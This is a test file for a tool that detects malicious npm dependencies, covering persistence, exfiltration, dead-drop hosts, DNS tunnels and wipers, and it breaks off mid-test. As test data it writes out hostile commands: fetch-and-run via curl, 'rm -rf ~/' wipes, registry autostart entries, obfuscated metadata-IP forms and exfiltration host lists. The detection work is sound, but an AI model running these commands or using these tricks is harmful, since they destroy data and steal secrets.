import { describe, it, expect } from 'vitest';
import {
  detectDnsTunnels,
  detectHostBeacons,
  detectExfilChains,
  isOrdinaryLocalEndpoint,
  detectTechnique,
  isAgentInstructionPath,
  isAltRuntimeEscape,
  isCiIdentityEnv,
  isCiWorkflowPath,
  isCloudMetadataHost,
  isDeadDropHost,
  isDetachedProcess,
  isDnsBypass,
  isEditorHookPath,
  isInternalTarget,
  isGitHookPath,
  isLocalServicePivot,
  isManifestTamper,
  isOidcTokenExchange,
  isRegistryPublish,
  isSecretEgress,
  isServicePersistenceCommand,
  isServicePersistencePath,
  isTlsVerificationDisabled,
  isWipeCommand,
  isWipeTarget,
  normalizeIpv4,
  isOutsideProject,
  isExecutableDrop,
  projectRootOf,
} from '../../src/domain/threat.js';
import { extractPort } from '../../src/domain/host.js';
import type { DhEvent } from '../../src/domain/event.js';

describe('normalizeIpv4 — evasion-resistant IPv4 parsing', () => {
  it.each([
    ['169.254.169.254', '169.254.169.254'], // dotted decimal
    ['2852039166', '169.254.169.254'], // single decimal (the classic SSRF trick)
    ['0xA9FEA9FE', '169.254.169.254'], // single hex
    ['0xa9.0xfe.0xa9.0xfe', '169.254.169.254'], // dotted hex
    ['0251.0376.0251.0376', '169.254.169.254'], // dotted octal
    ['::ffff:169.254.169.254', '169.254.169.254'], // IPv4-mapped IPv6
    ['169.16689662', '169.254.169.254'], // inet_aton 2-part (a.rest24)
    ['169.254.43518', '169.254.169.254'], // inet_aton 3-part (a.b.rest16)
    ['0xa9.0xfea9fe', '169.254.169.254'], // 2-part with hex tail
  ])('normalizes %s → %s', (input, expected) => {
    expect(normalizeIpv4(input)).toBe(expected);
  });

  it('leaves numeric-looking non-IPs and out-of-range parts unchanged', () => {
    expect(normalizeIpv4('169.999999999999')).toBe('169.999999999999'); // tail overflow
    expect(normalizeIpv4('300.1')).toBe('300.1'); // first octet > 255
  });

  it('leaves non-integer hosts unchanged', () => {
    expect(normalizeIpv4('example.com')).toBe('example.com');
    expect(normalizeIpv4('metadata.google.internal')).toBe('metadata.google.internal');
  });
});

describe('isCloudMetadataHost — cloud instance-metadata endpoints', () => {
  it.each([
    'http://169.254.169.254/latest/meta-data/', // AWS IMDS
    '169.254.169.254:80',
    'http://2852039166/', // decimal-encoded AWS IMDS
    'http://0xA9FEA9FE/latest/', // hex-encoded
    '169.254.170.2', // ECS task metadata
    'http://169.254.170.23/v1/credentials', // EKS Pod Identity
    '100.100.100.200', // Alibaba
    '[fd00:ec2::254]:80', // AWS IMDS over IPv6
    'http://metadata.google.internal/computeMetadata/v1/', // GCP
    'metadata.goog',
    'metadata.google.internal.', // trailing DNS root dot
    'http://169.16689662/latest/meta-data/', // inet_aton 2-part AWS IMDS
    'http://instance-data/latest/meta-data/', // AWS VPC DNS alias
    'instance-data.ec2.internal',
    'metadata.tencentyun.com', // Tencent Cloud
    '169.254.0.23', // Tencent Cloud metadata IP
  ])('flags %s', (detail) => {
    expect(isCloudMetadataHost(detail)).toBe(true);
  });

  it.each([
    'https://api.example.com/v1',
    'registry.npmjs.org:443',
    '169.254.169.253', // adjacent link-local, not metadata
    '10.0.0.1',
  ])('does not flag %s', (detail) => {
    expect(isCloudMetadataHost(detail)).toBe(false);
  });
});

describe('isDeadDropHost — public dead-drop / relay C2 channels', () => {
  it.each([
    'https://mainnet.infura.io/v3/KEY', // blockchain RPC (the keyv Ethereum-C2 vector)
    'eth.llamarpc.com',
    'api.etherscan.io:443',
    'cloudflare-eth.com',
    'https://api.telegram.org/bot123/sendMessage', // chat exfil
    'discord.com',
    'canary.discord.com:443',
    'pastebin.com/raw/abc',
    'https://0x0.st/',
    'transfer.sh',
    'gateway.pinata.cloud', // IPFS gateway
    'cloudflare-ipfs.com',
  ])('flags %s', (detail) => {
    expect(isDeadDropHost(detail)).toBe(true);
  });

  it.each([
    'https://registry.npmjs.org/', // the real registry, not a dead drop
    'api.github.com',
    'raw.githubusercontent.com', // high-FP: deliberately not in the set
    'example.com',
    'notpastebin.com.evil.test', // suffix trick: not actually under pastebin.com
  ])('does not flag %s', (detail) => {
    expect(isDeadDropHost(detail)).toBe(false);
  });
});

describe('isInternalTarget — SSRF redirect payoff (internal / metadata IPs)', () => {
  it.each([
    '127.0.0.1', // loopback
    '10.5.5.5', // private
    '172.16.0.1',
    '172.31.255.255',
    '192.168.1.1',
    '169.254.169.254', // link-local / cloud metadata
    '100.100.100.200', // (also CGNAT range) Alibaba metadata
    '0.0.0.0',
    '::1', // IPv6 loopback
    '[::1]',
    'fe80::1', // IPv6 link-local
    'fd00:ec2::254', // IPv6 ULA (AWS IMDS over IPv6)
    '::ffff:10.0.0.1', // IPv4-mapped private
    '2130706433', // decimal 127.0.0.1
    '0x7f000001', // hex 127.0.0.1
  ])('flags %s', (ip) => {
    expect(isInternalTarget(ip)).toBe(true);
  });

  it.each([
    '93.184.216.34', // public (example.com)
    '8.8.8.8',
    '1.1.1.1',
    '172.32.0.1', // just outside 172.16/12
    '192.169.0.1', // not 192.168/16
    '2606:2800:220:1:248:1893:25c8:1946', // public IPv6
    'api.example.com', // a hostname is not an internal IP
  ])('does not flag %s', (ip) => {
    expect(isInternalTarget(ip)).toBe(false);
  });
});

describe('isCiWorkflowPath — CI/CD pipeline persistence across providers', () => {
  it.each([
    // GitHub Actions and the compatible forges.
    '/repo/.github/workflows/shai-hulud.yml',
    '/repo/.github/workflows/ci.yaml',
    '.github/workflows/deploy.yml',
    'C:\\proj\\.github\\workflows\\x.yml',
    '/repo/.gitea/workflows/ci.yml',
    '/repo/.forgejo/workflows/ci.yaml',
    // Local / composite GitHub Action manifests.
    '/repo/.github/actions/build/action.yml',
    '/repo/.github/actions/setup/action.yaml',
    // Dot-dir configs.
    '/repo/.circleci/config.yml',
    '/repo/.buildkite/pipeline.yml',
    '/repo/.woodpecker.yml',
    '/repo/.woodpecker/build.yml',
    // Single-file root pipeline definitions.
    '/repo/.gitlab-ci.yml',
    '/repo/azure-pipelines.yml',
    '/repo/.travis.yml',
    '/repo/bitbucket-pipelines.yml',
    '/repo/.drone.yml',
    '/repo/appveyor.yml',
    '/repo/.cirrus.yml',
    '/repo/Jenkinsfile',
    // Windows trailing-junk (silently dropped by the OS, so it opens the file).
    '/repo/.gitlab-ci.yml ',
    'C:\\proj\\.github\\workflows\\x.yml.',
  ])('flags %s', (path) => {
    expect(isCiWorkflowPath(path)).toBe(true);
  });

  it.each([
    '/repo/.github/dependabot.yml', // not under workflows/
    '/repo/.github/workflows/', // the directory, no file
    '/repo/src/workflows/x.yml', // not under .github
    '/repo/.github/workflows/notes.txt', // not a yaml file
    '/repo/.github/actions/build/README.md', // action dir, not the manifest
    '/repo/config.yml', // a plain config file, not a CI definition
    '/repo/src/travis.yml', // not the root .travis.yml basename
  ])('does not flag %s', (path) => {
    expect(isCiWorkflowPath(path)).toBe(false);
  });
});

describe('isGitHookPath — git-hook persistence', () => {
  it.each([
    '/repo/.git/hooks/pre-commit',
    '/repo/.git/hooks/post-checkout',
    '/repo/.git/hooks/pre-push',
    '.git/hooks/prepare-commit-msg',
    'C:\\proj\\.git\\hooks\\post-merge',
    '/repo/.husky/pre-commit',
    '/repo/.husky/post-checkout',
    '/repo/.git/hooks/pre-commit ', // Windows trailing space
  ])('flags %s', (path) => {
    expect(isGitHookPath(path)).toBe(true);
  });

  it.each([
    '/repo/.git/hooks/pre-commit.sample', // git's inert template
    '/repo/.git/hooks/README', // not an executable hook name
    '/repo/.husky/_/husky.sh', // Husky's own internals
    '/repo/.husky/_/.gitignore',
    '/repo/hooks/pre-commit', // not under .git or .husky
    '/repo/.git/config', // not a hook
  ])('does not flag %s', (path) => {
    expect(isGitHookPath(path)).toBe(false);
  });
});

describe('isEditorHookPath — editor/AI-agent hook persistence (keyv worm)', () => {
  it.each([
    '/repo/.vscode/tasks.json', // runOn: folderOpen auto-run
    '/repo/.vscode/settings.json', // tool-path RCE
    '/repo/.vscode/launch.json',
    'C:\\proj\\.vscode\\tasks.json',
    '/repo/my.code-workspace',
    '/repo/.claude/settings.json', // SessionStart hook
    '/repo/.claude/settings.local.json',
    '/repo/.claude/hooks/on-start.sh',
    '/repo/.cursor/mcp.json',
    '/repo/.windsurf/mcp.json',
    '/repo/.devcontainer/devcontainer.json', // postCreateCommand
    '/repo/.devcontainer/backend/devcontainer.json', // nested
    '/repo/.idea/runConfigurations/app.xml', // JetBrains
    '/repo/.envrc', // direnv
    '/repo/.vscode/tasks.json ', // Windows trailing junk
  ])('flags %s', (path) => {
    expect(isEditorHookPath(path)).toBe(true);
  });

  it.each([
    '/repo/.vscode/extensions.json', // recommendations, not executable
    '/repo/.vscode/notes.json',
    '/repo/.claude/README.md',
    '/repo/src/settings.json', // not under an editor dir
    '/repo/.devcontainer/Dockerfile',
    '/repo/config.code-workspace/inner.txt', // dir named like a workspace, then a file
    '/repo/.idea/workspace.xml', // not a run configuration
  ])('does not flag %s', (path) => {
    expect(isEditorHookPath(path)).toBe(false);
  });
});

describe('isRegistryPublish — registry self-replication', () => {
  it.each([
    'npm publish',
    'npm publish --access public',
    'pnpm publish',
    'yarn publish',
    '/usr/local/bin/npm publish',
  ])('flags %s', (command) => {
    expect(isRegistryPublish(command)).toBe(true);
  });

  it.each(['npm install', 'npm run build', 'node publish.js', 'git publish-branch'])(
    'does not flag %s',
    (command) => {
      expect(isRegistryPublish(command)).toBe(false);
    },
  );
});

describe('detectTechnique — capability + detail → named technique', () => {
  it('maps each capability to its technique', () => {
    expect(detectTechnique('net.connect', 'http://169.254.169.254/')).toBe(
      'cloud-metadata',
    );
    expect(detectTechnique('net.resolve', '2852039166')).toBe('cloud-metadata');
    expect(detectTechnique('net.connect', 'mainnet.infura.io:443')).toBe('dead-drop-c2');
    expect(detectTechnique('net.resolve', 'api.telegram.org')).toBe('dead-drop-c2');
    expect(detectTechnique('fs.write', '/r/.github/workflows/x.yml')).toBe(
      'ci-workflow-persistence',
    );
    expect(detectTechnique('fs.write', '/r/.gitlab-ci.yml')).toBe(
      'ci-workflow-persistence',
    );
    expect(detectTechnique('fs.write', '/r/.git/hooks/pre-commit')).toBe(
      'git-hook-persistence',
    );
    expect(detectTechnique('fs.write', '/r/.husky/pre-commit')).toBe(
      'git-hook-persistence',
    );
    expect(detectTechnique('fs.write', '/r/.vscode/tasks.json')).toBe(
      'editor-hook-persistence',
    );
    expect(detectTechnique('fs.write', '/r/.claude/settings.json')).toBe(
      'editor-hook-persistence',
    );
    expect(detectTechnique('process.spawn', 'npm publish')).toBe('registry-publish');
  });

  it('returns null for mundane calls', () => {
    expect(detectTechnique('net.connect', 'api.example.com:443')).toBeNull();
    expect(detectTechnique('fs.write', '/r/dist/index.js')).toBeNull();
    expect(detectTechnique('process.spawn', 'npm install')).toBeNull();
    expect(detectTechnique('fs.read', '169.254.169.254')).toBeNull(); // wrong capability
  });
});

function ev(partial: Partial<DhEvent>): DhEvent {
  return {
    capability: 'fs.read',
    package: 'evil',
    origin: 'dependency',
    detail: '',
    stack: [],
    sensitive: false,
    allowed: true,
    blocked: false,
    timestamp: 0,
    ...partial,
  };
}

describe('detectExfilChains — secret-read then network by the same dependency', () => {
  it('flags a package that read a secret and then reached the network', () => {
    const chains = detectExfilChains([
      ev({ capability: 'fs.read', detail: '/home/a/.npmrc', sensitive: true }),
      ev({ capability: 'net.connect', detail: 'webhook.site:443' }),
    ]);
    expect(chains).toEqual([
      { package: 'evil', secret: '/home/a/.npmrc', sink: 'webhook.site:443' },
    ]);
  });

  // Found by importing pm2: it reads PM2_SECRET_KEY and its neighbours, then
  // connects to its own daemon's socket file. Nothing leaves the machine.
  it.each([
    '/home/a/.pm2/interactor.sock',
    './run/app.sock',
    '../daemon.sock',
    '\\\\.\\pipe\\interactor.sock',
    '\\\\?\\pipe\\rpc.sock',
  ])('does not take a socket file on this machine for the network: %s', (detail) => {
    expect(
      detectExfilChains([
        ev({ capability: 'env.read', detail: 'PM2_SECRET_KEY', sensitive: true }),
        ev({ capability: 'net.connect', detail }),
      ]),
    ).toEqual([]);
    expect(isOrdinaryLocalEndpoint(detail)).toBe(true);
  });

  it('still flags the network after a connection to a local socket', () => {
    expect(
      detectExfilChains([
        ev({ capability: 'env.read', detail: 'NPM_TOKEN', sensitive: true }),
        ev({ capability: 'net.connect', detail: '/home/a/.pm2/interactor.sock' }),
        ev({ capability: 'net.connect', detail: 'webhook.site:443' }),
      ]),
    ).toEqual([{ package: 'evil', secret: 'NPM_TOKEN', sink: 'webhook.site:443' }]);
  });

  // A container runtime's control socket is a way out of the machine's rules.
  it.each(['/var/run/docker.sock', '/run/podman/podman.sock'])(
    'keeps a control socket as a sink: %s',
    (detail) => {
      expect(
        detectExfilChains([
          ev({ capability: 'fs.read', detail: '/home/a/.npmrc', sensitive: true }),
          ev({ capability: 'net.connect', detail }),
        ]),
      ).toEqual([{ package: 'evil', secret: '/home/a/.npmrc', sink: detail }]);
    },
  );

  it.each([
    'webhook.site:443',
    '203.0.113.42:4444',
    'https://collector.example/x',
    'udp://198.51.100.7:53',
    '[2001:db8::1]:443',
    'localhost:6379',
  ])('never takes a network target for a local one: %s', (detail) => {
    expect(isOrdinaryLocalEndpoint(detail)).toBe(false);
  });

  it('does not flag network BEFORE the secret read (causal order matters)', () => {
    expect(
      detectExfilChains([
        ev({ capability: 'net.connect', detail: 'api.x.com:443' }),
        ev({ capability: 'fs.read', detail: '/home/a/.ssh/id_rsa', sensitive: true }),
      ]),
    ).toEqual([]);
  });

  it('does not cross packages: pkg A reads, pkg B connects', () => {
    expect(
      detectExfilChains([
        ev({ package: 'a', capability: 'fs.read', detail: '/s/.npmrc', sensitive: true }),
        ev({ package: 'b', capability: 'net.connect', detail: 'x.com:443' }),
      ]),
    ).toEqual([]);
  });

  it('ignores first-party application code and non-sensitive reads', () => {
    expect(
      detectExfilChains([
        ev({
          origin: 'application',
          package: null,
          capability: 'fs.read',
          sensitive: true,
        }),
        ev({ origin: 'application', package: null, capability: 'net.connect' }),
      ]),
    ).toEqual([]);
    expect(
      detectExfilChains([
        ev({ capability: 'fs.read', detail: '/app/config.json', sensitive: false }),
        ev({ capability: 'net.connect', detail: 'x.com:443' }),
      ]),
    ).toEqual([]);
  });

  it('reports each package once (its first egress after a secret)', () => {
    const chains = detectExfilChains([
      ev({ capability: 'env.read', detail: 'NPM_TOKEN', sensitive: true }),
      ev({ capability: 'net.resolve', detail: 'evil.example.com' }),
      ev({ capability: 'net.connect', detail: 'evil.example.com:443' }),
    ]);
    expect(chains).toHaveLength(1);
    expect(chains[0]?.sink).toBe('evil.example.com');
  });
});

describe('isAltRuntimeEscape — a second JS runtime as a way out of the monitor', () => {
  it.each([
    './.cache/bun install', // the 2026 dropper's own shape
    '/tmp/bun run stage2.js',
    'sh -c "$HOME/.cache/bun run loader.js"',
    'curl -sL https://example.invalid/b -o /tmp/deno && /tmp/deno run -A x.ts',
    'C:\\Users\\dev\\AppData\\Local\\Temp\\bun.exe run x.js',
    '/var/folders/x/T/downloads/node stage2.js', // a *dropped* node counts too
  ])('flags %s whoever ran it', (command) => {
    expect(isAltRuntimeEscape(command, 'application')).toBe(true);
    expect(isAltRuntimeEscape(command, 'dependency')).toBe(true);
  });

  it.each([
    'bun install',
    'bun x some-tool',
    'deno run -A build.ts',
    '/usr/local/bin/bun run build',
    'sh -c "bun run build"',
    'npm run build && bun test',
  ])('flags %s from a dependency but not from the application', (command) => {
    expect(isAltRuntimeEscape(command, 'dependency')).toBe(true);
    expect(isAltRuntimeEscape(command, 'unknown')).toBe(true);
    expect(isAltRuntimeEscape(command, 'application')).toBe(false);
  });

  it('does not flag a runtime named as an argument rather than run', () => {
    // The false-positive that would make this signal useless: a package manager
    // *installing* bun is not a package *escaping* into bun.
    expect(isAltRuntimeEscape('npm install bun', 'dependency')).toBe(false);
    expect(isAltRuntimeEscape('npm install --save-dev deno bun', 'dependency')).toBe(
      false,
    );
    expect(isAltRuntimeEscape('echo bun', 'dependency')).toBe(false);
  });

  it('does not flag ordinary node re-execution', () => {
    expect(isAltRuntimeEscape('node build.js', 'dependency')).toBe(false);
    expect(isAltRuntimeEscape('/usr/local/bin/node -e "1"', 'dependency')).toBe(false);
    expect(isAltRuntimeEscape('node-gyp rebuild', 'dependency')).toBe(false);
    expect(
      isAltRuntimeEscape('git clone https://example.invalid/bun', 'dependency'),
    ).toBe(false);
  });
});

describe('isServicePersistencePath — OS-level autostart entries', () => {
  it.each([
    '/home/dev/.config/systemd/user/miasma-monitor.service', // Miasma
    '/etc/systemd/system/gh-token-monitor.service',
    '/home/dev/.config/systemd/user/beacon.timer',
    '/Users/dev/Library/LaunchAgents/com.example.updater.plist', // mastra
    '/Library/LaunchDaemons/com.example.root.plist',
    '/etc/cron.d/backup', // TrapDoor
    '/etc/crontab',
    '/var/spool/cron/crontabs/dev',
    '/home/dev/.ssh/authorized_keys',
    'C:\\Users\\dev\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk',
    '/home/dev/.config/autostart/updater.desktop',
  ])('flags %s', (path) => {
    expect(isServicePersistencePath(path)).toBe(true);
  });

  it.each([
    '/home/dev/project/dist/index.js',
    '/home/dev/.config/systemd/user/README.md', // not a unit file
    '/home/dev/.ssh/known_hosts',
    '/home/dev/Library/Preferences/com.example.plist',
  ])('leaves %s alone', (path) => {
    expect(isServicePersistencePath(path)).toBe(false);
  });
});

describe('isServicePersistenceCommand — registering an autostart entry', () => {
  it.each([
    'launchctl load -w ~/Library/LaunchAgents/com.example.plist',
    'launchctl bootstrap gui/501 /tmp/x.plist',
    'systemctl --user enable --now beacon.service',
    'crontab -',
    '/bin/sh -c "crontab /tmp/job"',
    'schtasks /create /tn Updater /tr C:\\x.exe /sc onlogon',
    'sc create updater binPath= C:\\x.exe',
    'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe',
    // The second autostart CryRaster's payload writes (SafeDep, 2026-12-18).
    'reg add HKCU\\Environment /v UserInitMprLogonScript /d C:\\x.exe',
  ])('flags %s', (command) => {
    expect(isServicePersistenceCommand(command)).toBe(true);
  });

  it.each([
    'crontab -l',
    'systemctl status nginx',
    'launchctl list',
    'npm run build',
    'reg add HKCU\\Environment /v EDITOR /d vim',
    'reg query HKCU\\Environment /v UserInitMprLogonScript',
  ])('leaves the read-only verb %s alone', (command) => {
    expect(isServicePersistenceCommand(command)).toBe(false);
  });
});

describe('isTlsVerificationDisabled — only the value that actually disables it', () => {
  it('flags the disabling write', () => {
    expect(isTlsVerificationDisabled('NODE_TLS_REJECT_UNAUTHORIZED=0')).toBe(true);
  });

  it('does not flag putting verification back, or a deletion', () => {
    expect(isTlsVerificationDisabled('NODE_TLS_REJECT_UNAUTHORIZED=1')).toBe(false);
    expect(isTlsVerificationDisabled('NODE_TLS_REJECT_UNAUTHORIZED (deleted)')).toBe(
      false,
    );
    expect(isTlsVerificationDisabled('NODE_OPTIONS=--require /tmp/x.js')).toBe(false);
  });
});

describe('detectTechnique — the 0.13 techniques', () => {
  it('names the alternative-runtime escape, and respects origin', () => {
    expect(detectTechnique('process.spawn', 'bun install', 'dependency')).toBe(
      'alt-runtime-escape',
    );
    expect(detectTechnique('process.spawn', 'bun install', 'application')).toBeNull();
    // Default origin is the untrusting reading.
    expect(detectTechnique('process.spawn', './.cache/bun install')).toBe(
      'alt-runtime-escape',
    );
  });

  it('names service persistence from either half', () => {
    expect(
      detectTechnique('fs.write', '/home/d/.config/systemd/user/beacon.service'),
    ).toBe('service-persistence');
    expect(detectTechnique('process.spawn', 'crontab -')).toBe('service-persistence');
  });

  it('names a TLS teardown and an AI-credential read', () => {
    expect(detectTechnique('env.write', 'NODE_TLS_REJECT_UNAUTHORIZED=0')).toBe(
      'tls-verification-disabled',
    );
    expect(detectTechnique('env.write', 'NODE_OPTIONS=--require /tmp/x.js')).toBeNull();
    expect(detectTechnique('fs.read', '/home/d/.claude/.credentials.json')).toBe(
      'ai-credential-theft',
    );
    expect(detectTechnique('fs.read', '/home/d/.codex/auth.json')).toBe(
      'ai-credential-theft',
    );
    expect(detectTechnique('fs.read', '/home/d/project/src/index.ts')).toBeNull();
  });

  it('names the 2026 dead-drop channels added in 0.13', () => {
    for (const host of [
      'https://evil.workers.dev/c2',
      'api.mainnet-beta.solana.com:443',
      'abc.ic0.app',
      'wss://relay.damus.io',
      'https://1a2b.ngrok-free.app/x',
      'https://webhook.site/deadbeef',
      'https://x.trycloudflare.com',
    ]) {
      expect(isDeadDropHost(host)).toBe(true);
      expect(detectTechnique('net.connect', host)).toBe('dead-drop-c2');
    }
  });
});

describe('request catchers — where a probe sends what it found', () => {
  it('names the catcher MAL-2026-22230 posted a package.json to, and its kind', () => {
    for (const host of [
      'https://sniff.requestcatcher.com/test1',
      'https://abc.requestbin.com/',
      'https://x.free.beeceptor.com/hook',
      'abc123.oast.fun:443',
      'https://abc123.oastify.com/',
      'abc123.burpcollaborator.net',
      'https://abc123.interact.sh/',
      'abc.dnslog.cn',
      'x.ceye.io',
      // Where the 2026-12-19 preview-build stealer posted, one topic per PR.
      'https://ntfy.sh/a-random-topic',
      // Relay list and payload of the fake `@tsconfig/strictest` (2026-12-21).
      'https://relay-sync.surge.sh/nodes.json',
    ]) {
      expect(isDeadDropHost(host), host).toBe(true);
      expect(detectTechnique('net.connect', host), host).toBe('dead-drop-c2');
    }
  });

  it('names a DNS lookup under one, which is all an out-of-band probe needs', () => {
    expect(detectTechnique('net.resolve', 'build-host-7.abc123.oast.fun')).toBe(
      'dead-drop-c2',
    );
  });

  it('does not match a name that merely contains one', () => {
    expect(isDeadDropHost('https://myrequestcatcher.com.example.org/')).toBe(false);
    expect(isDeadDropHost('https://notoast.fun.example/')).toBe(false);
    expect(isDeadDropHost('toast.fun:443')).toBe(false);
  });
});

describe('isDetachedProcess — the survive-the-install spawn', () => {
  it('flags a dependency detaching a child, not the application', () => {
    const detail = 'node payload.js [detached, stdio dropped]';
    expect(isDetachedProcess(detail, 'dependency')).toBe(true);
    expect(isDetachedProcess(detail, 'unknown')).toBe(true);
    expect(isDetachedProcess(detail, 'application')).toBe(false);
    expect(detectTechnique('process.spawn', detail, 'dependency')).toBe(
      'detached-process',
    );
  });

  it('leaves an ordinary foreground spawn alone', () => {
    expect(isDetachedProcess('node build.js', 'dependency')).toBe(false);
    expect(detectTechnique('process.spawn', 'node build.js', 'dependency')).toBeNull();
  });

  it('ranks the sharper technique first when a spawn is both', () => {
    // A detached Bun escape is still reported as the escape: that is the move
    // that defeats monitoring, and detachment is how it survives.
    expect(
      detectTechnique('process.spawn', './.cache/bun run x [detached]', 'dependency'),
    ).toBe('alt-runtime-escape');
  });
});

describe('isManifestTamper — ChainDrop’s propagation step', () => {
  it.each([
    '/app/node_modules/left-pad/package.json',
    '/app/node_modules/@scope/pkg/package.json',
    '/app/node_modules/a/node_modules/b/package.json',
    'node_modules/left-pad/package.json',
  ])('flags %s', (path) => {
    expect(isManifestTamper(path)).toBe(true);
    expect(detectTechnique('fs.write', path)).toBe('manifest-tamper');
  });

  it('leaves the root manifest alone — npm version and changesets write it', () => {
    expect(isManifestTamper('/app/package.json')).toBe(false);
    expect(detectTechnique('fs.write', '/app/package.json')).toBeNull();
  });

  it('leaves other files inside a package alone', () => {
    expect(isManifestTamper('/app/node_modules/left-pad/index.js')).toBe(false);
    expect(isManifestTamper('/app/node_modules/.package-lock.json')).toBe(false);
  });
});

describe('isLocalServicePivot — reaching infrastructure on the local network', () => {
  it.each([
    '127.0.0.1:6379', // the Strapi campaign's Redis entry point
    'redis://127.0.0.1:6379',
    'localhost:5432',
    '10.0.0.5:3306',
    '172.17.0.1:2375', // the Docker bridge — the API is a container escape
    'http://192.168.1.10:2379/v2/keys',
    '[::1]:27017',
    '169.254.1.1:10250', // kubelet
  ])('flags %s', (detail) => {
    expect(isLocalServicePivot(detail)).toBe(true);
    expect(detectTechnique('net.connect', detail)).toBe('local-service-pivot');
  });

  it('needs both halves — a hosted database is how half the ecosystem runs', () => {
    expect(isLocalServicePivot('redis.example.com:6379')).toBe(false);
    expect(isLocalServicePivot('db.example.com:5432')).toBe(false);
  });

  it('does not flag an internal address on an ordinary port', () => {
    expect(isLocalServicePivot('127.0.0.1:3000')).toBe(false);
    expect(isLocalServicePivot('http://localhost:8080/health')).toBe(false);
    expect(isLocalServicePivot('127.0.0.1')).toBe(false); // no port at all
  });

  it('does not outrank the sharper network techniques', () => {
    expect(detectTechnique('net.connect', 'http://169.254.169.254:2375/')).toBe(
      'cloud-metadata',
    );
  });
});

describe('extractPort', () => {
  it.each([
    ['127.0.0.1:6379', 6379],
    ['https://user:pw@host:2376/path', 2376],
    ['[::1]:5432', 5432],
    ['http://host:8500/v1/kv?x=1', 8500],
  ])('reads the port from %s', (detail, expected) => {
    expect(extractPort(detail)).toBe(expected);
  });

  it.each(['host', 'https://host/path', '[::1]', 'host:notaport', '::1', 'host:99999'])(
    'returns null for %s',
    (detail) => {
      expect(extractPort(detail)).toBeNull();
    },
  );
});

describe('detectDnsTunnels — chunked exfiltration over subdomain labels', () => {
  const resolve = (pkg: string, host: string): DhEvent =>
    ({
      capability: 'net.resolve',
      package: pkg,
      origin: 'dependency',
      detail: host,
      stack: [],
      sensitive: false,
      allowed: false,
      blocked: false,
      timestamp: 0,
    }) as DhEvent;

  // 24+ chars of base32/base64url — what a chunked archive actually looks like.
  const chunk = (n: number): string => `${'mzxw6ytboi4dpmrqgqzs4nbo'}${n}extra`;

  it('flags a stream of encoded labels under one apex', () => {
    const events = [0, 1, 2, 3, 4].map((n) =>
      resolve('node-ipc', `${chunk(n)}.exfil.example.com`),
    );
    const [tunnel] = detectDnsTunnels(events);
    expect(tunnel?.package).toBe('node-ipc');
    expect(tunnel?.apex).toBe('example.com');
    expect(tunnel?.queries).toBe(5);
  });

  it('does not flag a single long label — DKIM, ACME and CDN keys look the same', () => {
    expect(
      detectDnsTunnels([resolve('mailer', `${chunk(0)}._domainkey.example.com`)]),
    ).toEqual([]);
    expect(detectDnsTunnels([resolve('certbot', '_acme-challenge.example.com')])).toEqual(
      [],
    );
  });

  it('does not flag ordinary hostnames however many there are', () => {
    const events = [
      'api.example.com',
      'cdn.example.com',
      'registry.npmjs.org',
      'd1a2b3c4.cloudfront.net',
      'assets.example.com',
      'static.example.com',
    ].map((host) => resolve('http-client', host));
    expect(detectDnsTunnels(events)).toEqual([]);
  });

  it('counts distinct labels, not repeats of one', () => {
    const events = [0, 0, 0, 0, 0, 0].map((n) =>
      resolve('noisy', `${chunk(n)}.exfil.example.com`),
    );
    expect(detectDnsTunnels(events)).toEqual([]);
  });

  it('ignores the application’s own resolutions', () => {
    const events = [0, 1, 2, 3, 4].map(
      (n) =>
        ({
          ...resolve('x', `${chunk(n)}.exfil.example.com`),
          package: null,
          origin: 'application',
        }) as DhEvent,
    );
    expect(detectDnsTunnels(events)).toEqual([]);
  });
});

describe('isWipeTarget — the token-revocation wiper, from Node', () => {
  it.each([
    '/',
    '//',
    '/home/alice',
    '/home/alice/',
    '/Users/alice',
    '/home',
    '/Users',
    '/root',
    '/var/root',
    'C:\\Users\\alice',
    'c:/users',
    'C:\\',
  ])('flags %s', (path) => {
    expect(isWipeTarget(path)).toBe(true);
  });

  it.each([
    '',
    '/home/alice/project/dist',
    '/Users/alice/.cache/foo',
    '/tmp/build',
    '/var/folders/x/T/dephawk-123',
    'C:\\Users\\alice\\AppData\\Local\\Temp\\x',
    'dist',
    './home',
    // A sibling that merely shares the prefix — the CVE-2026-58043 shape.
    '/home-backup',
  ])('leaves %s alone', (path) => {
    expect(isWipeTarget(path)).toBe(false);
  });
});

describe('isWipeCommand — `rm -rf ~/` in a shell', () => {
  it.each([
    'rm -rf ~/',
    'rm -rf ~',
    '/bin/rm -fr $HOME',
    'sh -c "rm -rf ${HOME}/*"',
    'rm -r -f /home/alice',
    'rm --recursive --force /',
    'Remove-Item -Recurse -Force $env:USERPROFILE',
    'cmd /c rd /s /q %USERPROFILE%',
    'curl -s api.github.com/user || rm -rf ~/',
  ])('flags %s', (command) => {
    expect(isWipeCommand(command)).toBe(true);
  });

  it.each([
    'rm -rf node_modules',
    'rm -rf ~/.cache/dephawk',
    'rm ~/notes.txt',
    'rm -f /tmp/x',
    'Remove-Item -Force $env:USERPROFILE\\x.txt',
    'git rm -r --cached .',
    'echo home',
  ])('leaves %s alone', (command) => {
    expect(isWipeCommand(command)).toBe(false);
  });
});

describe('isAgentInstructionPath — standing orders for an AI agent', () => {
  it.each([
    '/repo/CLAUDE.md',
    '/repo/AGENTS.md',
    '/repo/packages/web/GEMINI.md',
    '/repo/CLAUDE.local.md',
    '/repo/.cursorrules',
    '/repo/.windsurfrules',
    '/repo/.cursor/rules/security.mdc',
    '/repo/.clinerules/01.md',
    '/repo/.github/copilot-instructions.md',
    '/repo/.github/instructions/ts.instructions.md',
    '/repo/.claude/commands/scan.md',
    '/repo/.claude/skills/scan/SKILL.md',
    '/home/a/.claude/agents/helper.md',
  ])('flags %s', (path) => {
    expect(isAgentInstructionPath(path)).toBe(true);
  });

  it.each([
    '/repo/node_modules/foo/CLAUDE.md',
    '/repo/docs/claude.mdx',
    '/repo/README.md',
    '/repo/MY-AGENTS.md.bak',
    '/repo/.github/workflows/ci.yml',
  ])('leaves %s alone', (path) => {
    expect(isAgentInstructionPath(path)).toBe(false);
  });
});

describe('isEditorHookPath — every agent’s MCP / hook config', () => {
  it.each([
    '/repo/.mcp.json',
    '/home/a/.claude.json',
    '/repo/.vscode/mcp.json',
    '/home/a/.gemini/settings.json',
    '/home/a/.codex/config.toml',
    '/repo/.codex/hooks.json',
    '/repo/.cursor/hooks.json',
    '/repo/.amazonq/mcp.json',
    '/repo/.kiro/settings/mcp.json',
